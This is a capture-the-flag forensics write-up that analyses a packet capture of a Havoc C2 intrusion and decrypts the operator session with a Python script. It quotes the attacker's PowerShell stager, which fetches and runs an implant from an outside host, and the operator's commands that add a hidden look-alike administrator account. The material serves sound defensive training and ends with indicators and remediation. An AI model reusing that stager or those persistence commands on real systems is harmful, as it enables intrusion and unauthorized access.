---
difficulty: Medium
date: 2026-12-08
summary: One PCAP of Havoc C2 — carve the Demon's AES-256 key/IV out of its registration packet, then replay the whole encrypted operator session to recover the SID, IPv6, persistence account and exfiltrated file.
tags: [forensics, dfir, pcap, wireshark, c2, havoc, aes]
---

# Mayhem

A blue-team / network-forensics room, not a boot2root. You're handed a single packet capture, `traffic.pcapng`, of an attacker operating on a Windows server, and six questions to answer from it: the SID the attacker runs as, the server's link-local IPv6, a flag they printed, a persistence account they added, an important file they found, and the flag inside that file. The twist is in the room's poem — *beauty in disorder* — because almost everything you need is sitting inside **encrypted** C2 traffic, and the whole room is really about getting the key to decrypt it.

## First look at the capture

Open the PCAP and go straight to **Statistics → Protocol Hierarchy**. It's tiny — 636 packets, all IPv4/TCP, and **87.6% of the bytes are HTTP**. There is no IPv6 in the capture at all, which already tells you something: the link-local `fe80::` address the room asks for can't come from an actual IPv6 packet — it's going to appear as *text inside command output*.

**Statistics → Conversations → TCP** and **File → Export Objects → HTTP** show the shape of the intrusion between two hosts, `10.0.2.38` (the victim/server) and `10.0.2.37` (the attacker):

| Request | What it is |
|---------|------------|
| `GET /install.ps1` (291 B) from `10.0.2.37:1337` | PowerShell stager |
| `GET /notepad.exe` (95 kB) from `10.0.2.37:1337` | the implant, renamed |
| many `POST /` to `10.0.2.37` | the C2 channel (encrypted) |

Follow the `GET /install.ps1` stream and it's a plain downloader:

```powershell
$u = "http://10.0.2.37:1337/notepad.exe";
$p = "C:\Users\paco\Downloads\notepad.exe";
Invoke-WebRequest -Uri $u -OutFile $p;
(New-Object System.Net.WebClient).DownloadFile($u, $p);
Start-Process -Filepath $p
```

So the attacker is operating as **`paco`**, and `notepad.exe` is the actual implant dropped into `C:\Users\paco\Downloads\`. Following one of the big `POST /` bodies, though, is a wall of high-entropy bytes — `Content-Type: application/octet-stream`, `Transfer-Encoding: chunked`. The command I/O is encrypted, so none of the filter tricks (`frame contains "fe80"`, `"S-1-5-21"`, `"THM{"`) hit anything. That's the real puzzle.

## Identifying the C2: Havoc

Two tells name the framework. The payload is `demon.x64.exe` (the "Demon" is **Havoc**'s agent), and the C2 frames carry the magic bytes `0xDEADBEEF`, visible even in the raw hex of a POST body:

```
0030   20 13 18 79 00 00 00 00   00 10 de ad be ef 0e 9f
```

That matters because of *how* Havoc's Demon does crypto. Rather than a static key compiled into the binary, the Demon generates a fresh **AES-256 key and IV at runtime** and ships them **in cleartext inside its first registration packet**. Every later task and response is AES-256-**CTR** under that same key. In other words: the decryption key is in the capture itself — you never need to reverse the binary.

## Carving the key and IV from the registration packet

The first `POST /` after staging (here a 279-byte body) is the Demon's check-in, command ID `0x63`. Follow it as **Raw / Hex Dump** and the body breaks down like this:

| Offset | Bytes | Field |
|--------|-------|-------|
| `0x00` | `00000113` | remaining length (0x113 = 275; +4 = 279) |
| `0x04` | `deadbeef` | Havoc frame magic |
| `0x08` | `0e9fb7d8` | Demon session ID |
| `0x0C` | `00000063` | command ID `0x63` = registration |
| `0x10` | `00000000` | request field |
| `0x14` | 32 bytes | **AES-256 key** |
| `0x34` | 16 bytes | **AES-CTR IV** |
| `0x44` | 211 bytes | encrypted registration metadata |

That gives:

```
key = 946cf2f65ac2d2b868328a18dedcc296cc40fa28fab41a0c34dcc010984410ca
iv  = 8cd00c3e349290565aaa5a8c3aacd430
```

(A transcription pitfall worth naming: copying 66 hex chars instead of 64 — one stray nibble — throws a `non-hexadecimal number` error and shifts the IV window. The key is exactly 32 bytes / 64 hex.)

## Getting the offsets right

Two directions, two different header lengths, so the ciphertext starts at a different offset each way:

- **Agent → server** (`POST`): a 20-byte header (`len | deadbeef | demonID | cmdID | reqID`), ciphertext from **offset 20**.
- **Server → agent** (`200 OK`, chunked): a 12-byte header, ciphertext from **offset 12**.

A quick single-packet check against the 5781-byte output POST confirms offset 20 is right — decrypting from it yields readable `whoami /user` output:

```python
from Crypto.Cipher import AES

key = bytes.fromhex("946cf2f65ac2d2b868328a18dedcc296cc40fa28fab41a0c34dcc010984410ca")
iv  = bytes.fromhex("8cd00c3e349290565aaa5a8c3aacd430")
body = bytes.fromhex(open("post_5781.hex").read().strip())

for off in (16, 20, 24, 32):
    c = AES.new(key, AES.MODE_CTR, nonce=b"", initial_value=int.from_bytes(iv, "big"))
    pt = c.decrypt(body[off:])
    print(off, "".join(chr(b) if 32 <= b < 127 else "." for b in pt[:80]))
# offset 20 -> "...UserName..SID.==================..."
```

## Replaying the whole session

From there it's a parser: reassemble each TCP flow, split out HTTP messages (handling both `Content-Length` and chunked), auto-detect the `0x63` frame to grab key+IV, then AES-CTR-decrypt every C2 body — agent output at offset 20, server tasking at offset 12.

One gotcha on the server→agent side: Havoc encodes the `cmd.exe` arguments in **UTF-16LE**, so an ASCII-only strings sweep misses them (every character is followed by a `0x00`, dropping the printable ratio). Add a UTF-16LE pass and the operator's exact commands fall out.

The decrypted **agent output** (C2S) gives the recon, in order:

- `whoami /user` → `CLIENTSERVER\paco`, SID **`S-1-5-21-679395392-3966376528-1349639417-1103`** (High integrity, `SeDebugPrivilege` / `SeImpersonatePrivilege`).
- `ipconfig` → the server `10.0.2.38`, link-local IPv6 **`fe80::e134:1b0c:c8d5:3020%6`**.
- `systeminfo` → host `WIN-9H86M71MBE9`, domain `clientserver.thm`.
- a printed flag: `THM{redacted}`.
- `dir` of the Desktop, then `...\Files\`, then `type` of a CSV — ending in the file's contents.

The decrypted **server tasking** (S2C, offset 12, UTF-16LE) gives the commands whose output was just "The command completed successfully." — which is where the persistence account hides:

```
c:\windows\system32\cmd.exe /c net user administrato <redacted> /add
c:\windows\system32\cmd.exe /c net localgroup administrators administrato /add
c:\windows\system32\cmd.exe /c dir C:\Users\paco\Desktop\
c:\windows\system32\cmd.exe /c dir C:\Users\paco\Desktop\Files\
c:\windows\system32\cmd.exe /c type C:\Users\paco\Desktop\Files\clients.csv
```

The account is `administrato` — note the deliberately truncated name, no trailing `r`, trivially misread as `administrator`. Its password came straight off this tasking line (redacted here). `net user` only echoes a success string on stdout, so the credential is **only** recoverable from the inbound tasking frame, not the agent output — the reason the S2C direction has to be decrypted too.

The important file is **`C:\Users\paco\Desktop\Files\clients.csv`**, a table of ten user records, and the last row's "password" field is the second flag — `THM{redacted}` as the password of user `wrait9`.

## The full path, in one line

Victim pulls `install.ps1` → downloads `notepad.exe` (Havoc Demon) to `C:\Users\paco\Downloads\` and runs it → Demon registers (`0x63`) leaking its AES-256 key/IV in clear → operator runs recon (`whoami /user`, `ipconfig`, `systeminfo`, prints a flag) → adds `administrato` and pushes it into local Administrators → `dir`/`type`s `clients.csv` and reads it out.

## Mapped to ATT&CK

- **Ingress Tool Transfer** — staged `install.ps1` + Demon (T1105)
- **Command and Control** — Havoc over HTTP, AES-256-CTR app-layer encryption (T1071.001 / T1573)
- **Discovery** — `whoami`, `ipconfig`, `systeminfo`, directory listing (T1033 / T1016 / T1082 / T1083)
- **Persistence / Account Manipulation** — `net user … /add` (T1136.001), add to Administrators (T1098)
- **Collection** — read local file `clients.csv` (T1005)

## Indicators

| Type | Value |
|------|-------|
| C2 framework | Havoc (Demon `demon.x64.exe`), magic `0xDEADBEEF` |
| Teamserver | `10.0.2.37` (payloads on `:1337`, C2 `POST /` on `:80`) |
| Victim / server | `10.0.2.38` — `WIN-9H86M71MBE9`, `clientserver.thm` |
| Demon session ID | `0e9fb7d8` |
| AES-256 key | `946cf2f65ac2d2b868328a18dedcc296cc40fa28fab41a0c34dcc010984410ca` |
| AES-CTR IV | `8cd00c3e349290565aaa5a8c3aacd430` |
| Persistence account | `administrato` (added to local Administrators) |
| Accessed file | `C:\Users\paco\Desktop\Files\clients.csv` |

## Remediation

- **Don't let the C2 crypto save you — catch the behaviour.** The AES-256 channel is only readable here because the Demon leaks its key in the registration packet; don't rely on that. Detect the *pattern*: a fresh binary in a Downloads folder immediately beaconing fixed-size `POST /` requests to a raw IP is the signal, encrypted or not.
- **Egress control.** A workstation fetching an `.exe` from `10.0.2.37:1337` and then POST-beaconing to the same host should trip outbound policy — restrict and alert on direct-to-IP HTTP and non-standard ports.
- **Application allow-listing / masquerade detection.** `notepad.exe` running out of `C:\Users\paco\Downloads\` (not `System32`) is a textbook masquerade — WDAC/AppLocker and a hash check on "system" binary names would stop it.
- **Watch account creation.** `net user … /add` and additions to local Administrators are high-signal events — ship Security 4720/4732 to the SIEM and alert on them, especially look-alike names like `administrato`.
- **Protect the data at rest.** `clients.csv` full of credentials sitting on a user's Desktop is the crown-jewel problem — it shouldn't live in plaintext in a user profile, and bulk reads of it should be audited.
